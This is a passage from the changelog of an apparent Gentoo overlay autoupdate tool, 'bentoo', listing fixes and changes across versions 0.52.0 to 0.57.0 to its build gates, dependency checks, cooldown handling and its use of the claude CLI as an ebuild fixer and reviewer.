  source archive's top directory (`dev-lang/typescript`'s `tsc/`) can have its
  vendor tarball generated: `go mod vendor` runs in `<top>/<vendor_subdir>` and
  the tarball holds `<top>/<vendor_subdir>/vendor`. Before, generation stopped
  with "expected a single top directory holding go.mod".

### Fixed

- **Graduation never moves backwards or relabels an older commit.** A
  commit-tracked package whose upstream tagged a release after the installable
  snapshot (`vulkan-headers`, 2026-12-18) graduated its older commit as
  `1.4.372_p20261210`, which Portage ranks above the `1.4.372` release. The
  graduation keeps the snapshot's own base unless the commit is the tag itself,
  and refuses a target whose commit date is not later than the installable one.
- **An annotated highest tag is dereferenced to its commit.** The tag listing
  carries the tag object's SHA for annotated tags; the base resolver now fetches
  the commit it points at before comparing it with the tracked commit.
- **A target-policy gap the published version shares no longer waits for
  upstream.** When emerge refused a candidate's REQUIRED_USE only on an
  implementation `.autoupdate/targets.toml` requires and no published version
  offers either (`dev-python/conda` 26.11.0 on `python3_15`, 2026-12-18), the
  bump waited until upstream widened its `*_COMPAT`, while the published version
  with the same gap stayed what users got. The resolve and the build now run
  again with the group set to the newest implementation the candidate offers
  (`PYTHON_SINGLE_TARGET=python3_14`), and the PASS names that assignment. A
  regression (an implementation a published version offers) still fails.
- **The dependency check asks for build dependencies only.** `emerge -p
  --onlydeps` without `--onlydeps-with-rdeps=n` refused a candidate over a
  runtime dependency the build never needs (obscura, typescript-bin).
- **A build failure the gates attributed is reported once.** A broken patch
  printed `patches FAILED`, `configure SKIPPED` and a second, synthetic
  `configure FAILED` (qemu 11.2.0's repair re-validation). The synthetic gate
  is added only when no gate failed, and it replaces a SKIPPED entry for the
  same gate.
- **Option gate: flag-o-matic lines carry C defines, not options.**
  `filter-flags`, `replace-flags`, `is-flagq` and `test-flags` lines are skipped
  like `append-cppflags`: systemd 263's `filter-flags -D_FORTIFY_SOURCE=3` failed
  an otherwise clean bump.
- **An ambiguous archive is undetermined only when the ebuild passes options.**
  With no `-D` option passed, no archive can fail the option gate, so two npm
  tarballs of one version (`dev-util/playwright`) no longer turn HUMAN.
- **A Gentoo mirror's 4xx does not make an upstream 5xx repairable.** Portage
  tries `GENTOO_MIRRORS` first; a mirror 404 beside the upstream's 502 sent
  `www-client/chromium` to the LLM fixer, which removed a `SRC_URI` block.
- **go-module fetching modules in `src_unpack` is the ebuild's fault.** A Go
  ebuild with neither a vendor tarball nor `EGO_SUM` dies on `go mod verify`
  offline; it was reported as WAIT "environment". The patches gate now fails
  with the transcript's cause and the build fault classifier no longer blames
  the host.

### Security

- **`golang.org/x/net` v0.63.0 → v0.65.0** closes GO-2026-7051 (excessive CPU
  in IDNA processing) and GO-2026-7052 (excessive CPU in `ReverseProxy` when
  forwarding many trailers). govulncheck found neither reachable from
  bentoolkit's code, but both kept `make audit` red.

### Changed

- **Dependencies updated.** `golang.org/x/sys` v0.50.0 → v0.51.0,
  `chromedp/chromedp` v0.24.6 → v0.24.8 and `chromedp/cdproto` v0.161.3 →
  v0.161.8 (both linked only into the `chromedp`-tagged build), plus the
  indirect `golang.org/x` modules (`mod`, `text`, `tools`, `vuln`,
  `telemetry`), `mattn/go-runewidth` and the test-only `teatest`.

## [0.57.0] - 2026-12-14

### Added

- **`autoupdate.qa.concurrency` sets how many pkgcheck scans run at once.**
  0.56.4 fixed the bound at two; a host with more CPUs can now raise it, and
  a slow one lower it to one. It also bounds the manifest coverage scan. The
  value must be an integer of at least 1: `0`, a negative number, `1.5` or
  `"3"` stops the config from loading with an error that names the key.

### Fixed

- **A bump that runs no build gate waits for a same-run candidate it depends
  on.** A binary record (depth `none`) or a source record held at `options`
  never ran the dependency resolve, so net-vpn/nordvpn-gui-bin, which pins
  `~net-vpn/nordvpn-bin-${PV}` without `cooldown_with`, could be READY on its
  fetch gate and published by `--apply all` while nordvpn-bin stayed WAIT,
  leaving an ebuild nobody can install. When the run has siblings these bumps
  now resolve too; a dependency on another candidate of the run that is not a
  coupled partner adds a declined `dependencies` gate (WAIT, `depends on <cpv>
  (a candidate of this same run, so not published yet) … publish it first`).
  Nothing else the resolve says changes their verdict.
- **A warning that names a URL prints the whole URL.** The live view cut every
  routed log line to the terminal width, so the net-im/telegram-desktop-bin
  7.5.3 warning of 2026-12-13 ended in `…/tdesktop/relea…` and the URL could
  be neither opened nor copied. Log lines under the live view now wrap; a
  task's output tail is still cut to one row.
- **The prefetch says which file was slow and which failed, and why.** Its
  log line now carries `slowest`, `slowest_ms` and `failures` (each file with
  its HTTP status or error), so a 560 s prefetch with one 404 shows that the
  time went to the other file, not to the 404. A URL the prefetch got a 404
  from is not probed again by the "not published yet" check of the same
  apply.

### Changed

- **A reason naming a same-run candidate says what that candidate ended as.**
  On 2026-12-13 sci-ml/amd-gaia and app-misc/hermes-agent said "publish and
  install dev-python/openai-3.68.0 (a candidate of this same run …) first",
  while openai itself was WAIT on its own build dependencies. The check report
  now appends `[dev-python/openai-3.68.0 is itself WAIT in this run, so --apply
  does not publish it either: <its reason>]`, or, for a READY candidate, that
  `--apply` publishes it and it then has to be installed.

## [0.56.4] - 2026-12-14

### Fixed

- **A pkgcheck scan killed by its timeout says so, and many scans no longer
  starve each other.** With `--concurrency 10`, about twelve
  media-plugins/gst-plugins-* QA scans were killed at two minutes and reported
  as `pkgcheck failed …: signal: killed` (2026-12-13). A batch now runs at most
  two pkgcheck scans at once, each budget starting once its slot is held; a
  scan that times out is retried once and then reported as `pkgcheck timed out
  after 2m0s … this is not a QA finding`. The manifest coverage scan shares the
  slots.
- **A bump whose option gate could not choose an archive is no longer READY.**
  app-office/libreoffice-l10n@testing and app-office/libreoffice@testing
  27.2.0.0_beta1 were READY and published on a passing `patches` gate while
  the option gate was SKIPPED with "cannot tell which of 180 (22) distfiles".
  That skip now keeps the check from READY (HUMAN, the repair bundle names the
  option gate) and `--apply` refuses to publish it. Among several plain
  release names the one named after the package now wins, so
  `libreoffice-27.2.0.0.beta1.tar.xz` is read over
  `libreoffice-help-27.2.0.0.beta1.tar.xz`.
- **An ebuild with a no-op `src_configure` skips the option gate as not
  applicable.** It passes no configure option, so there is nothing to compare;
  app-office/libreoffice-l10n (language and help packs only) no longer turns
  HUMAN on every check because no pack is the main archive.
- **A REQUIRED_USE refusal from this host's USE is reported as such.**
  media-plugins/gst-plugins-zbar-1.28.10 was SKIPPED because "whether this host
  holds the build dependencies … could not be determined", while emerge had
  refused media-gfx/zbar's `introspection? ( gtk )` under this host's USE. The
  reason now names the refused package and constraint and points at
  `/etc/portage/package.use`; the bump still waits on the host.

## [0.56.3] - 2026-12-13

### Fixed

- **The option gate and the bump review read `.zip` distfiles.** Both handed
  every archive to `tar`, so dev-util/lua-language-server-3.19.4's
  `-submodules.zip` was SKIPPED with "This does not look like a tar archive"
  (2026-12-13). A zip, by extension or by its `PK` header, is now listed and
  read with the standard library under the same 30 s timeout and 4 MiB cap;
  a member name that is absolute or climbs out with `..` is never read.
- **The option gate picks the release archive among several that carry the
  version.** media-video/wireplumber-0.5.21 (`-docs.tar.xz` beside the
  release) and app-mobilephone/scrcpy-5.1 (a prebuilt `scrcpy-server-v5.1`
  beside it) were SKIPPED with "cannot tell which of 2 distfiles". A name
  with no archive extension now loses to one that has one, and a single
  plain `<pn>-<version>.<ext>` wins over names with a suffix after the
  version. Two plain names, or two suffixed ones, are still declined by name.
- **A python-any-r1 `PYTHON_COMPAT` gap is the ebuild's, not a missing host
  package.** media-plugins/gst-plugins-qt6-1.28.10 (`PYTHON_COMPAT=(
  python3_{11..13} )`) was reported as "install dev-lang/python-3.13.18_p1" on
  a python3_15-only host. When a missing interpreter lies outside the
  implementations `.autoupdate/targets.toml` requires and the ebuild's
  `PYTHON_COMPAT` offers none of them, the reason now names the
  `PYTHON_COMPAT` and the edit ("widen PYTHON_COMPAT in the ebuild to include
  python3_15"). It waits like a REQUIRED_USE gap the published versions share,
  and fails the `required-use` gate when a published version offers a required
  implementation.
- **`overlay validate` reads a REQUIRED_USE refusal through the target
  policy.** app-arch/rpm-6.1.1's `python? ( exactly-one-of ( ... ) )` refusal
  was reported as "could not be determined"; it now names the gap and the
  edit, as `overlay autoupdate` does, and so does the python-any-r1 case above.
  The REQUIRED_USE reasons of both commands now end with the ebuild edit
  (`add python3_15 to PYTHON_COMPAT in the ebuild`).
- **A kept mirror whose header and tags already acknowledge it stops being
  told to update them.** dev-qt/qtwebengine:6 says "python3_15 is no longer a
  reason for it" and tags its ICU 79 patch, yet every `autoupdate --check`
  asked for a header and tag update. When a comment carries that phrase and
  every reported divergence sits under a `BENTOO-DIVERGENCE` tag beyond the
  python target, the mirror is logged at INFO instead, and `overlay compare`'s
  `mirror-kept` detail asks for no edit.
- **"Not published" no longer hides a file the GitHub release carries.**
  app-arch/rpm 6.1.1 was reported as "upstream has not published
  rpm-6.1.1.tar.bz2 yet, retry later" because its mirror answered 404, while
  the GitHub release its registry record probes listed that very file. When
  the record's `url` is a GitHub releases API endpoint, the check now reads
  the release, and when an asset carries the missing file's name the reason
  says the file is published, names its URL and asks for SRC_URI to point
  there. The bump still waits; nothing rewrites SRC_URI and the LLM fixer is
  not called.
- **A candidate rebuilt from ::gentoo is derived and logged once per run.**
  One `--check` logged "candidate rebuilt from ::gentoo's ebuild of the same
  version" (or "carried forward from our ebuild") two to four times per
  package, because the proof digest, the staged tree and each sibling build
  re-ran the rebuild. The result is now kept for the run.
- **`--apply all` groups the unproven bumps.** Instead of one full "Apply
  Result" block per bump that only waited for a proof, each repeating the same
  reason, they are listed in one "Not proven" section, grouped by reason, with
  the next step (`bentoo overlay autoupdate --check --llm <package>`) said
  once. Applied, failed, held and waiting bumps keep their block.
- **The registry reconciliation words held packages as --clean does.** The
  older ebuilds of held packages (app-office/libreoffice, dev-lang/rust,
  sys-kernel/bentoo-kernel …) were listed as ebuilds no entry claims, next to
  "Remove them with --clean", although their records exist and --clean keeps
  them as Held. They now have a group of their own ("kept on purpose
  (hold = true), never swept by --clean"); the pt_BR and es headings, which
  read "ebuilds without an entry are kept", are corrected too.
- **`overlay compare` no longer prints one registry line's `patched` text on
  another line's version.** With `dev-cpp/gtkmm@3.24` patched and
  `dev-cpp/gtkmm@4` silent, the 4.24.0 row said "patched — declared by
  dev-cpp/gtkmm@3.24"; media-gfx/inkscape 1.5_alpha (`@testing`) showed
  `@stable`'s text. A declaration now lands only on a version its own line's
  `:slot`/`series` selects. The package still counts as patched for the
  verdict and for `overlay prune`, and a difference on the silent line's
  version is reported (and reviewed) as undeclared.
- **The mirror-ahead finding is stated once, not on ~200 rows.** "Ahead of
  ::gentoo but still shaped as a mirror" is grouped by reason in a new block,
  "Findings Shared by Many Versions", with the count and every version
  (`shared_findings` in the JSON), so rows and the notes under each table no
  longer repeat it and the keep groups collapse again. `KEYWORDS="-* ~amd64"`
  (prebuilt binaries) no longer counts as off the `~amd64` baseline.
- **The unread-comparisons note says why.** It used to open every run with
  "409 comparisons were never read: … a review that was attempted and failed"
  when no review was requested. The count is now split (`unread_by`: not
  requested, versions differ, refused, failed); the warning is printed only
  when a review failed or the content check could not read an equal pair, and
  otherwise one neutral line says the review was not requested and how it runs
  (`--no-review`, `claude` CLI on PATH).

## [0.56.2] - 2026-12-13

### Fixed

- **A bump to a version ::gentoo already ships starts from ::gentoo's
  ebuild.** The gst-plugins-* 1.28.10 bumps of 2026-12-12 were our 1.28.9
  renamed: stable KEYWORDS carried forward, and gst-plugins-good missed the
  test fix and orc floor ::gentoo had put into its own 1.28.10. When ::gentoo
  carries the target version and our copy differs from it only in
  `PYTHON_COMPAT`, `KEYWORDS` and comments, the candidate is now ::gentoo's
  ebuild rebuilt the way a re-mirror is; otherwise our ebuild is carried
  forward as before. The re-mirror rebuild also accepts a package with no
  `PYTHON_COMPAT` on any side.

## [0.56.1] - 2026-12-13

### Security

- **Toolchain go1.27.5.** go1.27.4's net/http, net/http/internal/http2 and
  encoding/json carry GO-2026-7038, -7049, -7051 and -7052, which govulncheck
  reports as reachable, so `make audit` failed on main. golang.org/x/net stays
  at 0.63.0 until 0.64.0 clears the 7-day cooldown (2026-12-15); govulncheck
  finds its two advisories unreachable from this code.

### Fixed

- **An archive named with underscores belongs to its version.** dev-libs/boost
  1.93.0 ships `boost_1_93_0.tar.bz2`; the options gate of its repair declined
  that file as "not belonging to version 1.93.0", because no spelling of a
  version replaced its dots with underscores. That spelling is now tried, with
  the same whole-token boundaries (`1_93_01` and `11_93_0` stay other releases).
- **A coupled pair blocked by the installed copy of its partner can be
  proved.** gst-plugins-va 1.28.10 waited for the host to remove
  `::gentoo`'s gst-plugins-bad, which blocks the split va package, while the
  overlay's bad 1.28.10 was its `cooldown_with` partner in the same run and
  itself waited on va, so neither could ever publish. An installed package
  that blocks the candidate now counts as a coupled partner not yet published
  when it is a `cooldown_with` partner with a candidate in the run: the phases
  up to patches run, and the bump is published only together with it.
- **A check no longer loses a host's packages to a passing outage.** Once a
  host's circuit breaker opened, every later package of that host failed fast
  for the rest of the pass (dev-cpp/eigen, both inkscape lines and
  sane-backends on gitlab.com on 2026-12-12, which answered again seconds
  later). `--check` now waits for the breakers to go half-open and re-checks
  those packages once, one at a time; a package that still fails keeps the
  re-check's error.

## [0.56.0] - 2026-12-12

### Added

- **The Claude account can be managed by kyomei.** With
  `autoupdate.llm.kyomei.enabled: true`, every spawned `claude` agent —
  autoupdate's fixers and reviewer, `--check --llm`, `overlay compare`'s two
  reviews — runs in a configuration directory of bentoo's own
  (`$XDG_DATA_HOME/bentoo/claude` by default) into which kyomei delivers an
  access token. kyomei's timer renews it and, with `five_hour`/`weekly`
  thresholds set, moves it to the account with the most quota left mid-run;
  bentoo never holds a refresh token. An account that needs a login fails the
  run fast, naming `kyomei add`, instead of each agent failing on its own. Off
  by default. See [Claude account via kyomei](docs/configuration.md#claude-account-via-kyomei).

### Fixed

- **"Login expired · Please run /login" reads as a missing login.** The
  `claude` CLI's newer wording was not on the list of authentication
  failures, so a run on an expired login failed every agent one by one as an
  ordinary failure instead of stopping at the first with the remedy.

### Changed

- **`--check` reports a held package whose upstream moved.** `hold = true` used
  to skip the fetch entirely, so on 2026-12-09 upstream's
  `net-im/telegram-desktop` 7.5.2 appeared in no report: the record was held
  at 7.5.1, and a hold means "never auto-bump", not "never look". An enabled
  held record is now fetched and compared like any other, report-only. A newer
  upstream shows as `on hold` with `hold = true: bump by hand`, counted in a
  note of its own and not as a pending update; nothing is queued, validated,
  built or written, and `--apply` keeps refusing a held record. Upstream equal
  to the current version is up to date; a failed fetch is a check failure like
  any other. The check never rewrites a held record: one whose ebuild is gone
  is reported orphaned and is no longer auto-disabled. `enabled = false`
  records are still skipped. A full `--check` makes one more fetch per held
  record (106 in the overlay today).
- **`--revive-list` and `--check --revivable` also list retirements whose
  upstream is ahead of ::gentoo.** They considered only orphans
  (`disabled_by = "auto"`), so a package retired with a reason
  (`net-im/telegram-desktop`, "::gentoo caught up", 2026-11-07) was never
  reported when upstream got ahead of ::gentoo again with 7.4.1, and the revive
  was found by hand. A retirement (`disabled_by` states a reason, or no
  origin) is now listed under "Retired, Upstream Ahead of ::gentoo" with its
  reason, under the same rule as an orphan: no ebuild left in the overlay and
  upstream strictly newer than ::gentoo's highest version. `--revive all`
  still revives orphans only, and prints the exact
  `bentoo overlay autoupdate --revive <pkg>` command for each retirement it
  left. A declined record (`hold = true` with `enabled = false`) is still never
  listed.

### Fixed

- **A coupled pair that pins each other's version no longer waits forever.**
  `media-libs/mesa` pins `~dev-util/mesa_clc-${PV}` and the two are bumped to
  the same snapshot. On 2026-12-10 `--check` reported mesa_clc READY and mesa
  WAIT (`publish and install dev-util/mesa_clc-… first`), and `--apply` then
  held mesa_clc for mesa, as coupled bumps are published together: neither
  could ever be published (`sys-apps/ai-jail` and `ai-jail-bin` the same).
  When everything the host lacks is a candidate of the same run that the
  record names in `cooldown_with`, the build gates now run the phases up to
  `patches` without it. A bump whose policy asks for `patches` is READY, with a
  note naming the partner; a deeper policy reaches `patches` and stays WAIT,
  because those phases need the partner installed; a failure of those phases
  stays WAIT and is never handed to the LLM fixer. The stage record lists the
  partner (`published_with`), and `--apply` promotes the tree only when that
  version is already in the overlay or is published together with the bump in
  the same run. A sibling that is not coupled still waits, as before.
- **A validation row states what stopped the bump, not that Meson does not
  apply.** Every row of a cargo, Go or prebuilt package opened with `options:
  … build system undetermined, but cargo was found …; review: … is built with
  cargo, not Meson …`, and the reason the bump waited came third; READY rows
  carried the same text. A gate that does not apply to the package now adds
  nothing to the row unless nothing else explains it, and the build gates'
  reasons come before the option gate's and the reviewer's. The sentences
  stay in `--json`, the stage record and the debug log.
- **`--apply all` counts a pending vendor upload apart from failures.** A bump
  whose generated vendor tarball waits for a manual upload was summed under
  `Failed`. The summary now prints `Upload pending: N (upload the tarball,
  then run --apply again)`; the exit status is unchanged.
- **`overlay compare` no longer reports an incomplete run for a pair it
  refuses by design.** A package whose two versions differ
  (`app-editors/zed` `1.30.2_pre` against ::gentoo `1.30.2`) was counted in
  "Run Incomplete" and listed under "Left Without an Answer", beside a note
  saying the refusal is by design. It is now listed under "Not Compared:
  Versions Differ" (`not_compared` in the JSON export, a new key) and the run
  stays complete; `unanswered` and `not_evaluated` keep the lookups that
  failed, the reviews that did not return and the ebuilds that could not be
  read.
- **A mirror ::gentoo passed after dropping its version is no longer "kept
  for its divergence".** On 2026-12-10 `--check` and `overlay compare` said
  `sys-auth/polkit-128` was kept for the line `inherit meson pam …` and told
  the maintainer to update its header instead of retiring it. The mirror was
  pure: ::gentoo had deleted 128 for 128-r1, which lists `python3_15` and
  rewrote that line itself. A mirror is now "kept" only when the difference is
  known to be ours: ::gentoo still carries our exact version to compare with,
  or a `BENTOO-DIVERGENCE` tag declares more than the python target. Otherwise
  the report has a block of its own (`mirror-unattributed` in compare): a
  **retire candidate** when the ebuild's tags declare only the python target,
  **cannot tell** when it has no tag, each naming the first differing line and
  ::gentoo's ebuild to compare with. A same-version divergence (a patch in
  `PATCHES`, a file under `files/`) is still kept.
- **A `claude` call that exits non-zero says why.** A failed `overlay compare`
  review printed `review failed (exited non-zero)` and logged an INFO line
  with no cause. The call's record is now a WARN with `exit_code`,
  `stderr_tail` and `cli_said`, and names a missing login with its remedy; the
  error and the "Left Without an Answer" row carry the exit status and the
  same text. An error reply whose cause was only in `result` used to read
  `claude CLI failed (success): `; it now quotes it. Quoted text is one line
  of at most 300 characters, with terminal escapes removed and anything named
  or shaped like a credential masked.
- **No message claims a commit or a push that does not happen.** `autoupdate
  --clean` asked to delete ebuilds "from the overlay, which auto-commits and
  publishes", then said "review the diff before it is published", and left
  the tree uncommitted; `--apply` ended with "don't forget to commit". No
  autoupdate, prune or cooldown mode has ever run `git commit` or `git push`:
  only `bentoo overlay commit` and `bentoo overlay push` do. The prompts, the
  closing lines and the `--clean`, `--fix`, `--yes` and `--mark-auto-disabled`
  help now say that nothing was committed or pushed and name the commands
  that publish (`overlay add --autoupdate` after an apply). Behaviour is
  unchanged. See "What autoupdate commits and pushes" in
  [docs/autoupdate.md](docs/autoupdate.md).

## [0.55.0] - 2026-12-09

### Changed

- **`--check --llm` validates packages in parallel.** The validation ran one
  package at a time, so each package's download waited for the previous
  package's whole build: on the 2026-12-09 run, 45 manifests whose downloads
  lasted seconds each took 25 minutes in a strict line. It now runs
  `--concurrency` packages at once, as `--apply all` does; downloads stay
  bounded by `autoupdate.manifest.concurrency` and a graduation target still
  runs right after its candidate. Results and depth-escalation warnings keep
  plan order.
- **One build at a time by default.** `--check --llm` and `--apply all` now run
  the build gates of one package at a time (was two), and the check holds the
  same build slot the apply already held — without it the parallel check would
  start one build per worker. The new `autoupdate.build.concurrency` key raises
  the bound.

- **Dependencies updated.** `chromedp/chromedp` v0.24.4 → v0.24.6 and
  `chromedp/cdproto` v0.160.12 → v0.161.3 (both linked only into the
  `chromedp`-tagged build). chromedp v0.24.5 makes `Events`, `BrowserEvents`
  and `Console` return the context's error when their context ends, as their
  docs promise; cdproto moves to the Chrome 161 protocol definitions. No
  security fix is involved.

## [0.54.0] - 2026-12-07

### Added

- **`bentoo overlay add --autoupdate` stages only the files the autoupdate
  wrote.** A bare `overlay add` stages every change in the checkout, so on
  2026-10-24 another session's unfinished validator code rode into three
  autoupdate commits of the overlay and was pushed under their messages. Every
  bump `autoupdate --apply` publishes now records the paths it changed in its
  package scope (the package directory, its md5-cache entries and
  `.autoupdate/packages.toml`), with their content hash, in
  `<git-dir>/bentoo/autoupdate-written.json` — per worktree, mode 0600, never
  tracked, written atomically under a lock.
  A failure to record never fails the bump: it is logged at WARN with the
  package and the run summary prints `Record:  paths not recorded`. Under
  `--apply all` one snapshot covers every candidate, since the concurrent
  applies all rewrite `.autoupdate/packages.toml`.
  `overlay add --autoupdate` then stages exactly the recorded paths still at
  the content the apply left (deletions included), refuses with
  `changed-since-apply` a path edited since and with `dirty-before-apply` one
  that already held uncommitted changes, lists every other change as left
  unstaged, and exits 1 on any refusal, on a missing record, or when the index
  already holds a path the autoupdate did not write (nothing is staged then).
  It takes no paths; bare `overlay add` is unchanged.

### Fixed

- **`--apply` no longer publishes one half of a coupled pair.** Packages
  grouped by `cooldown_with` in `packages.toml` (such as `media-libs/mesa`,
  which pins `~dev-util/mesa_clc-${PV}`) are now published together or not at
  all. A bump whose partner has a pending candidate that this run does not
  publish (not proven, waiting, failed, held, or not applied at all) stays
  WAIT in pending, and its line names the partner. Before, `mesa_clc` was
  published three days in a row while `mesa` stayed WAIT, leaving a slot
  conflict on `emerge -uDN`.
- **`--clean` keeps a version a coupled partner pins.** The sweep no longer
  removes a version that the newest ebuild of a `cooldown_with` partner
  shares, so `mesa_clc-<v>` stays while `mesa-<v>` is still the newest mesa.

### Changed

- **Dependencies updated.** `chromedp/chromedp` v0.24.0 → v0.24.4 and
  `chromedp/cdproto` v0.160.7 → v0.160.12, both linked only into the
  `chromedp`-tagged build. chromedp fixes a data race when attaching to an
  existing tab, and a browser that fails to start no longer makes the next
  action start a second one and panic. The terminal UI libraries move to
  their latest releases: `bubbletea` v1.3.11, `bubbles` v1.0.1, `lipgloss`
  v1.1.1 (no code change upstream, only the deprecation notice in favour of
  the v2 `charm.land` modules) and `x/ansi` v0.12.0 (adds a new escape
  sequence, nothing the TUI uses). The screens look the same. No security fix
  is involved.

## [0.53.0] - 2026-12-05

### Added

- **CPU and memory caps for the container build backend.**
  `autoupdate.build.container.cpus` and `.memory` become `run --cpus` and
  `run --memory` on every build container. The container sees none of the
  host's `MAKEOPTS`, so a build image made on a bigger machine took every core
  of the host it ran on (the 2026.11.12 image carries `-j32`). Unset keeps the
  old, uncapped behaviour; an invalid value stops the run naming the key.

### Fixed

- **A distfile upstream has not uploaded yet makes the bump WAIT, not HUMAN.**
  A release tagged before its archives were uploaded failed the manifest step
  on a 404, the LLM fixer was invoked although no ebuild edit could help, and
  the bump ended HUMAN (dev-util/goose-bin 1.62.0,
  app-editors/antigravity-bin 2.10.0.5643617398816768 and dev-util/codex
  0.174.0 on 2026-12-04). When the 404 URL has the same shape as the URL the
  published version fetched, and that URL still answers, the check now reports
  WAIT naming both URLs and skips the fixer. A 404 on a URL of any other shape
  still goes to the fixer, which can repair a changed template.

- **`overlay compare`'s summary counts match the rows it lists.** Packages
  ::gentoo does not carry are always kept but get no row in a plain run, and
  the summary counted them inside `keep`: on 2026-12-05 it read "keep 636"
  over a Keep block of 405 rows. They now have their own column ("only here,
  kept without comparison 231"), `keep` counts the compared packages, and the
  five columns sum to the scanned total. The `--export` JSON keeps
  `verdicts.keep` unchanged and adds `verdicts.keep_only_local`.
- **A "still shaped as a mirror" note names the version it is about.** The
  row carried the finding of whichever version the scan met first, so
  `app-text/calibre 9.20.0` read "version 9.19.0 is ahead of ::gentoo…" while
  the 9.20.0 sentence sat under the table. The row now carries the finding for
  the version it shows, and one about another version says "older version
  9.19.0 (newest: 9.20.0)".
- **pkgcheck in a staged tree reads the package's `metadata.xml`.** Staging
  copied the ebuild and `files/` but not `metadata.xml`, so the QA note after
  an LLM fix reported findings the published package does not have:
  `MissingRemoteId` and `UnknownUseFlags: 'aws', 'local-inference'` for
  dev-util/goose-1.62.0, whose `metadata.xml` declares both. The staged tree
  now carries it (a link stays a link), and those findings are gone.
- **A bump that was not published no longer starts its cooldown.** `--apply`
  writes the cooldown entry before it publishes the ebuild, and kept it when
  the apply then stopped: a vendor tarball left "upload pending" (no
  `upload_command`), a failed upload or a rolled-back promotion. The mask
  named a version the tree did not hold, and its clock ran from that run
  rather than from publication (app-crypt/age-1.4.0 and dev-util/shfmt-3.15.0
  on 2026-12-05). Such an entry is now withdrawn when the apply ends without
  the version; the `--apply` that publishes it adds the entry with its own
  time.
- **The installable snapshot of a commit-tracked line moves again.** For a
  `track = "commit"` line under the cooldown (mesa, obscura, the vulkan
  snapshots), `--check` queues a graduation target beside the candidate, but
  since `--apply` publishes only proven bumps and no check proved that
  version, the unmasked snapshot never moved. `--check --llm` now plans,
  stages and validates the graduation target right after its candidate, with
  its own row and verdict in the report, and `--apply` graduates it on that
  check's proof, logged at INFO. A proof older than the check that queued the
  target is not used; such a graduation is skipped at DEBUG as before.
- **An unproven snapshot graduation is no longer reported as a pending
  bump.** For a `track = "commit"` line under the cooldown, `--apply` first
  tries to graduate the installable snapshot to the commit the check queued
  beside the candidate. No check proves that version, so every `--apply` logged
  it as `apply: not published, no valid proof; kept in pending` next to the
  candidate it had just published (mesa, obscura and the vulkan snapshots on
  2026-12-05), although nothing was kept in pending. The skipped graduation is
  now logged at DEBUG only, and the candidate is applied as before.
- **A validation no longer tells you to release a version from the cooldown.**
  When a bump needed an overlay version still under the cooldown, the WAIT
  reason suggested `bentoo overlay cooldown confirm`, which publishes that
  version to every user, even on a host that already unmasks it through
  `cooldown.unmask` and only lacked it installed (media-libs/mesa and
  dev-util/mesa_clc on 2026-12-04). Such a version is now a plain `install`;
  on a host that does not unmask it, the reason says how to link
  `cooldown.unmask` or to validate in a lab VM.

- **A bump that lacks a target its published versions also lack now waits
  instead of failing.** The `required-use` gate tolerates a candidate missing
  an implementation `.autoupdate/targets.toml` requires when no published
  version offers it either, but emerge's pretend resolve then refused that same
  gap and a second `required-use` gate reported FAILED: the verdict showed both
  PASS and FAILED, the bump became `HUMAN` and a repair session was offered that
  could not help (`sci-ml/torchcodec` 1.0.0, `sci-ml/amd-gaia` 0.27.1,
  `sys-apps/amd-debug-tools` 0.3.1 on 2026-12-03). Such a refusal now declines
  the build gates as this host's (`WAIT`, no repair bundle), names the gap in
  the reason, and adds no second `required-use` gate. A refusal that involves a
  regression — an implementation a published version offers — still fails.
- **A bump whose dependency only another candidate of the run satisfies is no
  longer READY.** The host's dependency resolve read Portage's `[ebuild  r  U ]`
  line, a newer version pulled in by a sub-slot pin, as a reinstall of
  something already installed. On 2026-12-02 that let
  `dev-python/libvirt-python-12.10.0`, which requires
  `app-emulation/libvirt:0/12.10.0`, pass its build gates while libvirt 12.10.0
  existed only as a WAIT candidate of the same run, and `--apply` published an
  ebuild no system could install. Only `r` or `R` without a version change
  (`N`, `U`, `D`) now counts as a reinstall, so the bump waits with
  `publish and install app-emulation/libvirt-12.10.0 (a candidate of this same
  run …) first`.
- **A dependency that no ebuild satisfies fails the bump instead of making it
  wait.** When the resolve stops at `there are no ebuilds to satisfy "<atom>"`
  for one of the candidate's own dependencies, the new `dependencies` gate
  reports FAILED (HUMAN), naming the atom and saying whether the run holds
  another version of that package. Before, it was "could not be determined",
  a WAIT that read as this host's problem.
- **A slot conflict with an installed package that pins the previous version
  names that package.** `app-emulation/libvirt-12.10.0` waited with the raw
  emerge slot-conflict dump; it now waits with `bump dev-python/libvirt-python
  together with it (the installed dev-python/libvirt-python-12.9.0 pins
  app-emulation/libvirt:0/12.9.0)`.
- **A checksum list published as text no longer hides the release archive.**
  The options gate for `net-analyzer/wireshark-5.0.0` was skipped with
  "cannot tell which of 2 distfiles ... belongs to version 5.0.0:
  wireshark-5.0.0-signatures.txt, wireshark-5.0.0.tar.xz" (2026-12-03). The
  distfile picker now sets aside names ending in `-signatures.txt`,
  `-checksums.txt`, `SHA256SUMS` and `SHA512SUMS`, as it already did for
  `.sig`, `.asc` and `.sha256`. Other `.txt` distfiles are still read, since
  one can be the release itself.
- **An expired `claude` login is reported as such, and stops further LLM
  calls.** On 2026-12-03 an expired OAuth session made the build fixer for
  `net-analyzer/wireshark` fail with `claude fixer failed: exit 1
  (subtype=success)`, the cause buried in a `result:` line, and the package
  read as if a repair had been tried and failed; every later fixer and review
  call in the run failed the same way. bentoo now recognises the CLI's
  authentication failures and says "claude is not authenticated", quoting the
  CLI's own line, with the remedy: log in by running `claude` (or check the
  configured Anthropic API key), then re-run. The package's reason says
  the LLM fixer was unavailable, so no repair was attempted, and each fixer,
  the bump reviewer and the `overlay compare` review client stop starting
  `claude` for the rest of the run once it has answered that way.

## [0.52.0] - 2026-12-04

### Changed

- **The "behind its upstream" check reuses a recent fetch.** `overlay
  autoupdate` (`--check` and every mode that writes) and `overlay compare
  --realign --depth` fetched the overlay remote on every run, so with an ssh
  key behind a passphrase and no agent, each command asked for the passphrase
  again, even a minute apart. A fetch younger than the new
  `overlay.fetch_ttl` (seconds, default 600 = 10 minutes; read from the mtime
  of the checkout's `FETCH_HEAD`, which every fetch and pull rewrites) is now
  reused, and the warning or refusal says how old it is ("fetched 3m12s ago").
  An explicit `--fetch` always fetches; `fetch_ttl: 0` restores the old
  behaviour.
- **A bump's distfiles download in parallel.** Portage fetches one package's
  distfiles one after another, so a Rust or Go package with hundreds of crates
  spent most of its manifest step on round trips. Before `pkgdev manifest`
  runs on a staged bump, the missing http(s) distfiles of its SRC_URI are now
  downloaded `autoupdate.manifest.fetch_jobs` at a time (default 8), and
  `pkgdev` only digests them. A file that fails is left for `pkgdev` to fetch
